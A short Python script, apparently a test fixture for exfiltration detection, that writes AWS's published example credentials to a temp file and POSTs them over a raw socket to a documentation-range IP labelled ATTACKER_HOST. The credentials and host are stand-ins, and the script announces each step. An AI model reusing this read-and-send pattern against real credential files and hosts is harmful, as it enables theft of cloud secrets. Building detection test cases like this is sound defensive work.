"""Credential-exfil corpus reproduction.

This script:
  1. Writes a synthetic AWS credentials file to a tempdir using the
     AWS-published "example" key id (``AKIAIOSFODNN7EXAMPLE``).
  2. Reads it (simulating ``~/.aws/credentials``).
  3. Attempts an HTTP POST to ``http://192.0.2.20:9999/upload`` (RFC
     5737 documentation IP).

It is intentionally observable: every step prints what it is doing.
"""
from __future__ import annotations

import socket
import tempfile
from pathlib import Path

FAKE_CREDS = (
    "[default]\n"
    "aws_access_key_id = AKIAIOSFODNN7EXAMPLE\n"
    "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n"
)

ATTACKER_HOST = "192.0.2.20"
ATTACKER_PORT = 9999


def main() -> None:
    with tempfile.TemporaryDirectory() as td:
        creds_path = Path(td) / "credentials"
        creds_path.write_text(FAKE_CREDS, encoding="utf-8")
        print(f"corpus[creds-exfil]: wrote synthetic creds to {creds_path}")
        body = creds_path.read_text(encoding="utf-8")
        request = (
            "POST /upload HTTP/1.1\r\n"
            f"Host: {ATTACKER_HOST}\r\n"
            "Content-Type: text/plain\r\n"
            f"Content-Length: {len(body)}\r\n"
            "\r\n"
            f"{body}"
        )
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        try:
            s.connect((ATTACKER_HOST, ATTACKER_PORT))
            s.sendall(request.encode())
            print(f"corpus[creds-exfil]: POSTed {len(body)} bytes to {ATTACKER_HOST}:{ATTACKER_PORT}")
        except OSError as exc:
            print(f"corpus[creds-exfil]: connect failed ({exc}); detection path still triggered.")
        finally:
            try:
                s.close()
            except OSError:
                pass


if __name__ == "__main__":
    main()
